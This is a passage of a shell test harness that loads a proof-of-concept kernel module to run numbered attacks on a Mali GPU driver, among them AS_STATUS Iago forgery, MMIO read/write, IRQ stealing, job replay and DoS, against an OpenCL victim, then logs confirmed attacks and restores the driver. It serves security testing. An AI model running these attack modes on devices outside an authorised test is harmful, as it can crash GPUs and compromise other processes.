        "${_stdout_log}" "${_attack_log}" "${_report_log}"
}

run_p24_iago_attack() {
    _mode="$1"
    _name="$2"
    _cat="$3"
    _desc="$4"
    _mode_dir="${LOG_DIR}/mode${_mode}_${_name}"
    _stdout_log="${_mode_dir}/stdout.log"
    _insmod_err="${_mode_dir}/insmod.err"
    _dmesg_full_log="${_mode_dir}/dmesg.full.log"
    _dmesg_delta_log="${_mode_dir}/dmesg.delta.log"
    _dmesg_filtered_log="${_mode_dir}/dmesg.filtered.log"
    _attack_log="${_mode_dir}/attack_log.txt"
    _report_log="${_mode_dir}/report"
    _kmod_args="attack_mode=${_mode} p24_as=${P24_TARGET_AS} log_every=0"
    _insmod_rc=0
    _user_rc=125

    mkdir -p "${_mode_dir}"
    : > "${_stdout_log}"
    : > "${_insmod_err}"

    log "--- mode=${_mode} [${_name}] (${_cat}) ---"
    log "Description: ${_desc}"
    log "Parameters: ${_kmod_args}"

    if ! stop_user_poc_processes; then
        log "ERROR: a previous mali_user_poc process remains stuck"
        exit 1
    fi
    cleanup_kmod
    sleep 0.5
    begin_dmesg_capture "mode-${_mode}-${_name}"
    _dmesg_marker="${_DMESG_CAPTURE_MARKER}"
    _dmesg_marked="${_DMESG_CAPTURE_MARKED}"

    _kmod_basename=$(basename "${KMOD}")
    log "Loading P24 forgery mode before victim start: insmod ${_kmod_basename} ${_kmod_args}"
    _insmod_start=$(date +%s)
    # shellcheck disable=SC2086
    insmod "${KMOD}" ${_kmod_args} 2>"${_insmod_err}" || _insmod_rc=$?
    _insmod_end=$(date +%s)
    _insmod_secs=$((_insmod_end - _insmod_start))
    log "P24 kmod insmod returned: rc=${_insmod_rc}, elapsed=${_insmod_secs}s"

    if [ "${_insmod_rc}" -eq 0 ]; then
        _timeout_val=$(( TARGET_MS / 1000 + TIMEOUT_SECS + 10 ))
        log "Starting OpenCL victim with AS_STATUS forgery already armed..."
        run_with_timeout "${_timeout_val}" "${_stdout_log}" \
            "${USER_POC}" opencl \
                --processes "${PROCESSES}" \
                --contexts "${CONTEXTS}" \
                --target-ms "${TARGET_MS}" \
                --work-items "${WORK_ITEMS}"
        _user_rc=${_run_rc}
    else
        printf '[check:iago.p24_setup] failed: P24 forgery mode was not armed\n' \
            > "${_stdout_log}"
    fi

    if ! stop_user_poc_processes; then
        _CLIENT_RECOVERY_FAILED=true
        log "WARNING: a P24 victim process remains stuck before kmod unload"
    fi
    cleanup_kmod
    if [ "${_CLIENT_RECOVERY_FAILED}" = "true" ] &&
       stop_user_poc_processes; then
        _CLIENT_RECOVERY_FAILED=false
    fi
    if grep -q '^mali_mmio_poc_baseline ' /proc/modules 2>/dev/null; then
        _KMOD_RECOVERY_FAILED=true
        log "ERROR: P24 MMIO PoC module could not be unloaded"
    fi
    evaluate_iago_user_result "${_stdout_log}" "${_user_rc}"
    capture_iago_logs "${_dmesg_marker}" "${_dmesg_marked}" \
        "${_dmesg_full_log}" "${_dmesg_delta_log}" \
        "${_dmesg_filtered_log}" "${_attack_log}"

    if [ "${_insmod_rc}" -ne 0 ]; then
        _kernel_effect="KMOD_FAILED"
        _attack_result="KMOD_FAILED"
    elif grep -q "P24_FORGE" "${_attack_log}" 2>/dev/null; then
        _kernel_effect="IAGO_RETURN_FORGED"
        _attack_result="IAGO_FORGERY_CONFIRMED"
    else
        _kernel_effect="IAGO_TRIGGER_MISSED"
        _attack_result="IAGO_TRIGGER_MISSED"
    fi
    if [ "${_KMOD_RECOVERY_FAILED}" = "true" ]; then
        _kernel_effect="${_kernel_effect}+RECOVERY_FAILED"
    fi

    write_iago_result "${_mode}" "${_name}" "${_cat}" "${_desc}" \
        "${_kmod_args}" "${_stdout_log}" "${_attack_log}" "${_report_log}"
}

main() {
    set +e
    parse_args "$@"
    _parse_rc=$?
    set -e
    if [ "${_parse_rc}" -eq 1 ]; then
        return 0
    fi
    [ "${_parse_rc}" -eq 0 ] || return "${_parse_rc}"

    if ! select_attack_case; then
        return 2
    fi

    mkdir -p "${LOG_DIR}"

    banner "MMIO Attack Vector Test"
    log "Target: $(uname -n) $(uname -r)"
    _gpu=$(tr '\0' '\n' < /proc/device-tree/compatible 2>/dev/null | head -1 || echo unknown)
    log "GPU: ${_gpu}"
    log "Kmod: ${KMOD}"
    log "Mali platform driver: ${MALI_PLATFORM_DRIVER}"
    log "User PoC: ${USER_POC}"
    log "Log directory: ${LOG_DIR}"
    log "target-ms=${TARGET_MS} processes=${PROCESSES} contexts=${CONTEXTS} target-js=${TARGET_JS}"
	log "memstress-work-items=${MEMSTRESS_WORK_ITEMS} memstress-buffer-mib=${MEMSTRESS_BUFFER_MIB} mmu-stress-loops=${MMU_STRESS_LOOPS} mmu-poll-timeout-us=${MMU_POLL_TIMEOUT_US} cross-as-processes=${CROSS_AS_PROCESSES} cross-as-discovery-ms=${CROSS_AS_DISCOVERY_MS}"
	log "job-resubmit-processes=${JOB_RESUBMIT_PROCESSES} job-resubmit-poll-timeout-us=${JOB_RESUBMIT_POLL_TIMEOUT_US} replay-js=${JOB_RESUBMIT_REPLAY_JS}"
	log "pm-samples=${PM_SAMPLE_COUNT} pm-delay-us=${PM_SAMPLE_DELAY_US} p23-window-ms=${P23_POLL_MS} p23-delay-us=${P23_POLL_DELAY_US} p23-fault-va=${P23_FAULT_ADDRESS}"
    log "cooldown=${COOLDOWN_SECS}s recovery-cooldown=${RECOVERY_SECS}s timeout-recovery=${TIMEOUT_RECOVERY_SECS}s gpu-quiet=${GPU_QUIET_SECS}s target-as-count=${DESTRUCTIVE_AS_COUNT} irq-loops=${IRQ_STEAL_LOOPS} irq-delay-us=${IRQ_STEAL_DELAY_US}"
    log "strategy=staged-safe-recovery-no-reboot recovery-probe target-ms=${RECOVERY_PROBE_TARGET_MS} timeout=${RECOVERY_PROBE_TIMEOUT_SECS}s retries=${RECOVERY_PROBE_RETRIES}"
    if [ -n "${CASE_SELECTOR}" ]; then
        log "case-filter=${CASE_SELECTOR} selected=1"
    fi
    log ""

    _CLEANUP_ARMED=true
    check_prereqs

    log "Preflight: testing basic user-poc functionality..."
    _preflight_log="${LOG_DIR}/preflight.log"
    _preflight_ok=false

    log "Preflight: trying --processes ${PROCESSES} ..."
    run_with_timeout 15 "${_preflight_log}" \
        "${USER_POC}" opencl --processes "${PROCESSES}" --contexts "${CONTEXTS}" --target-ms 500 --work-items "${WORK_ITEMS}"
    _preflight_rc=${_run_rc}
    if [ "${_preflight_rc}" -eq 0 ] && opencl_success_seen "${_preflight_log}" && ! opencl_failure_seen "${_preflight_log}"; then
        _preflight_ok=true
    fi

    if [ "${_preflight_ok}" != "true" ] && [ "${PROCESSES}" -gt 1 ]; then
        log "Preflight: --processes ${PROCESSES} failed (rc=${_preflight_rc}); falling back to --processes 1"
        if ! stop_user_poc_processes; then
            log "ERROR: failed preflight left a stuck mali_user_poc process"
            exit 1
        fi
        PROCESSES=1
        run_with_timeout 15 "${_preflight_log}" \
            "${USER_POC}" opencl --processes 1 --contexts "${CONTEXTS}" --target-ms 500 --work-items "${WORK_ITEMS}"
        _preflight_rc=${_run_rc}
        if [ "${_preflight_rc}" -eq 0 ] && opencl_success_seen "${_preflight_log}" && ! opencl_failure_seen "${_preflight_log}"; then
            _preflight_ok=true
            log "Preflight: --processes 1 succeeded; using fallback. Note: DoS/preempt tests may be affected"
        fi
    fi

    if [ "${_preflight_ok}" != "true" ]; then
        log "ERROR: user-poc preflight failed (rc=${_preflight_rc})"
        log "Preflight output:"
        tail -10 "${_preflight_log}" | while IFS= read -r _l; do log "  ${_l}"; done
        exit 1
    fi
    _preflight_elapsed=$(extract_max_elapsed "${_preflight_log}" 2>/dev/null || true)
    _preflight_verify=""
    if grep -q "opencl.verify.*all.*match" "${_preflight_log}" 2>/dev/null; then
        _preflight_verify="verify_ok"
    fi
    log "Preflight passed: elapsed=${_preflight_elapsed:-N/A} ${_preflight_verify}"

    if ! cleanup_all; then
        log "ERROR: preflight cleanup did not reach a trustworthy state"
        exit 1
    fi

    if [ "${USE_KPROBE}" = "true" ]; then
        log "Loading kprobe observer module..."
        insmod "${KPROBE}" log_every=0 2>/dev/null || true
    fi

    echo "mode,name,category,insmod_rc,insmod_secs,user_rc,early,completion,outcome,attack_result,kernel_effect,verify_result,elapsed" \
        > "${LOG_DIR}/results.csv"

    _total=$(wc -l < "${RUN_ATTACKS_FILE}")
    _idx=0

    while IFS= read -r _entry; do
        _idx=$((_idx + 1))

        _mode=$(echo "${_entry}" | cut -d'|' -f1)
        _name=$(echo "${_entry}" | cut -d'|' -f2)
        _cat=$(echo "${_entry}" | cut -d'|' -f3)
        _tas=$(echo "${_entry}" | cut -d'|' -f4)
        _tjs=$(echo "${_entry}" | cut -d'|' -f5)
        _desc=$(echo "${_entry}" | cut -d'|' -f6)

        banner "[${_idx}/${_total}] Testing attack mode ${_mode}: ${_name}"
        case "${_mode}" in
            1)
                run_p1_iago_attack "${_mode}" "${_name}" "${_cat}" "${_desc}"
                ;;
	        24)
	            run_p24_iago_attack "${_mode}" "${_name}" "${_cat}" "${_desc}"
	            ;;
	        23)
	            run_p23_fault_attack "${_mode}" "${_name}" "${_cat}" "${_desc}"
	            ;;
            *)
                run_attack "${_mode}" "${_name}" "${_cat}" "${_tas}" "${_tjs}" "${_desc}"
                ;;
        esac

        if [ "${_MALI_P1_RESTORE_PENDING}" = "true" ] ||
           [ "${_KMOD_RECOVERY_FAILED}" = "true" ] ||
           [ "${_CLIENT_RECOVERY_FAILED}" = "true" ] ||
           [ "${_PLATFORM_TRANSITION_STUCK}" = "true" ]; then
            log "ERROR: attack cleanup did not restore a trustworthy driver state; stopping before the next PoC"
            exit 1
        fi

	        _post_mode_recovered=false
	        if [ "${_mode}" -eq 6 ] &&
	           { [ "${_outcome}" = "DOS_TIMEOUT" ] || [ "${_outcome}" = "USER_FAILED" ]; }; then
	            log "Stabilization cooldown ${RECOVERY_SECS}s before mode 6 recovery probe..."
	            sleep "${RECOVERY_SECS}"
	            wait_gpu_recovery_quiet
	            if ! run_recovery_probe \
	                "after mode 6 ${_outcome}/${_completion_state}"; then
	                exit 1
	            fi
	            _post_mode_recovered=true
	        fi
	        if { [ "${_mode}" -eq 9 ] || [ "${_mode}" -eq 10 ] ||
	             [ "${_mode}" -eq 11 ]; } &&
	           [ "${_insmod_rc}" -eq 0 ]; then
	            if ! grep -q 'attack_irq_mask_restore.*matched=1' \
	                "${_attack_log}" 2>/dev/null; then
	                _KMOD_RECOVERY_FAILED=true
	                log "ERROR: mode ${_mode} did not verify IRQ mask restoration; runtime unbind is unsafe, so a fresh boot is required"
	                exit 1
	            fi
	            log "Stabilization cooldown ${RECOVERY_SECS}s before mode ${_mode} IRQ-mask recovery probe..."
	            sleep "${RECOVERY_SECS}"
	            wait_gpu_recovery_quiet
	            if ! run_recovery_probe "after mode ${_mode} IRQ mask cleanup"; then
	                exit 1
	            fi
		            _post_mode_recovered=true
		        fi
		        if [ "${_mode}" -eq 15 ] && [ "${_insmod_rc}" -eq 0 ]; then
		            if ! grep -q 'check:attack_resubmit_cleanup source_js=.*completed=1.*raw_cleared=1.*mask_matched=1' \
		                "${_attack_log}" 2>/dev/null; then
		                _KMOD_RECOVERY_FAILED=true
		                log "ERROR: mode 15 did not verify replay-slot IRQ cleanup and mask restoration; a fresh boot is required"
		                exit 1
		            fi
		            log "Stabilization cooldown ${RECOVERY_SECS}s before mode 15 replay cleanup probe..."
		            sleep "${RECOVERY_SECS}"
		            wait_gpu_recovery_quiet
		            if ! run_recovery_probe "after mode 15 cross-slot replay cleanup"; then
		                exit 1
		            fi
		            _post_mode_recovered=true
		        fi
		        if [ "${_mode}" -eq 1 ]; then
            if ! run_recovery_probe "after P1 hook-free clean rebind"; then
                exit 1
            fi
            _post_mode_recovered=true
        fi

        if [ "${_idx}" -lt "${_total}" ]; then
            if [ "${_post_mode_recovered}" = "true" ]; then
                _cooldown="${COOLDOWN_SECS}"
            elif [ "${_outcome}" = "USER_OK" ] && [ "${_completion_state}" = "success" ]; then
                _cooldown="${COOLDOWN_SECS}"
            elif [ "${_outcome}" = "DOS_TIMEOUT" ]; then
                _cooldown="${TIMEOUT_RECOVERY_SECS}"
            else
                _cooldown="${RECOVERY_SECS}"
            fi
            log "Cooldown ${_cooldown}s..."
            sleep "${_cooldown}"
            if [ "${_cooldown}" != "${COOLDOWN_SECS}" ]; then
                wait_gpu_recovery_quiet
                if ! run_recovery_probe "after mode ${_mode} ${_outcome}/${_completion_state}"; then
                    exit 1
                fi
            fi
        elif [ "${_mode}" -eq 24 ]; then
            if [ "${_outcome}" = "DOS_TIMEOUT" ]; then
                _cooldown="${TIMEOUT_RECOVERY_SECS}"
            else
                _cooldown="${RECOVERY_SECS}"
            fi
            log "Final P24 recovery cooldown ${_cooldown}s..."
            sleep "${_cooldown}"
            wait_gpu_recovery_quiet
            if ! run_recovery_probe "after final mode ${_mode} ${_outcome}/${_completion_state}"; then
                exit 1
            fi
        elif [ -n "${CASE_SELECTOR}" ]; then
            if [ "${_post_mode_recovered}" = "true" ] ||
               { [ "${_outcome}" = "USER_OK" ] && [ "${_completion_state}" = "success" ]; }; then
                _cooldown="${COOLDOWN_SECS}"
            elif [ "${_outcome}" = "DOS_TIMEOUT" ]; then
                _cooldown="${TIMEOUT_RECOVERY_SECS}"
            else
                _cooldown="${RECOVERY_SECS}"
            fi
            log "Final single-case cooldown ${_cooldown}s..."
            sleep "${_cooldown}"
            if [ "${_cooldown}" != "${COOLDOWN_SECS}" ]; then
                wait_gpu_recovery_quiet
                if ! run_recovery_probe "after standalone mode ${_mode} ${_outcome}/${_completion_state}"; then
                    exit 1
                fi
            fi
        fi
    done < "${RUN_ATTACKS_FILE}"

    if ! cleanup_all; then
        log "ERROR: final cleanup did not reach a trustworthy state"
        exit 1
    fi

    banner "Test Complete - Result Summary"

    echo ""
    printf '%-6s %-22s %-16s %-10s %-8s %-8s %-18s %-12s %-24s %-14s %-10s %-8s\n' \
        "Mode" "Name" "Category" "insmod" "user-rc" "Early" "Completion" "Outcome" "Attack Result" "Kernel FX" "Verify" "Time"
    printf '%-6s %-22s %-16s %-10s %-8s %-8s %-18s %-12s %-24s %-14s %-10s %-8s\n' \
        "------" "----------------------" "----------------" "----------" "--------" "--------" "------------------" "------------" "------------------------" "--------------" "----------" "--------"

    while IFS=',' read -r m n c rc secs ur early comp out ar kf vr el; do
        [ "${m}" = "mode" ] && continue
        _insmod_summary="${rc}/${secs}s"
        printf '%-6s %-22s %-16s %-10s %-8s %-8s %-18s %-12s %-24s %-14s %-10s %-8s\n' \
            "${m}" "${n}" "${c}" "${_insmod_summary}" "${ur}" "${early}" "${comp}" "${out}" "${ar}" "${kf}" "${vr}" "${el}"
    done < "${LOG_DIR}/results.csv"

    echo ""
    log "Detailed logs: ${LOG_DIR}/"
    log "CSV results: ${LOG_DIR}/results.csv"
    log ""

    _total_attacks=$(tail -n +2 "${LOG_DIR}/results.csv" | wc -l)
    _dos_count=$(grep -c "DOS_TIMEOUT" "${LOG_DIR}/results.csv" || true)
    _failed_count=$(grep -c "USER_FAILED" "${LOG_DIR}/results.csv" || true)
    _corrupt_count=$(grep -c "SILENT_CORRUPTION" "${LOG_DIR}/results.csv" || true)
    _ok_count=$(grep -c "USER_OK" "${LOG_DIR}/results.csv" || true)
    _no_live_count=$(tail -n +2 "${LOG_DIR}/results.csv" | grep -c "NO_LIVE_VICTIM" || true)
    _valid_count=$((_total_attacks - _no_live_count))
	_attack_success_count=$(tail -n +2 "${LOG_DIR}/results.csv" | grep -Ec "IAGO_FORGERY_CONFIRMED|VICTIM_IMPACT_CONFIRMED|LEAK_CONFIRMED|MMIO_READ_CONFIRMED|MMIO_WRITE_CONFIRMED|MMIO_WRITE_RESTORED|MMU_COMMAND_CONFIRMED|IRQ_STEAL_CONFIRMED|JOB_REPLAY_CONFIRMED|ATTACK_CONFIRMED" || true)

    log "Stats: total=${_total_attacks} valid_windows=${_valid_count} no_live_victim=${_no_live_count} attacks_successful=${_attack_success_count} dos_timeouts=${_dos_count} user_failed=${_failed_count} silent_corruption=${_corrupt_count} victim_ok=${_ok_count}"

}

main "$@"
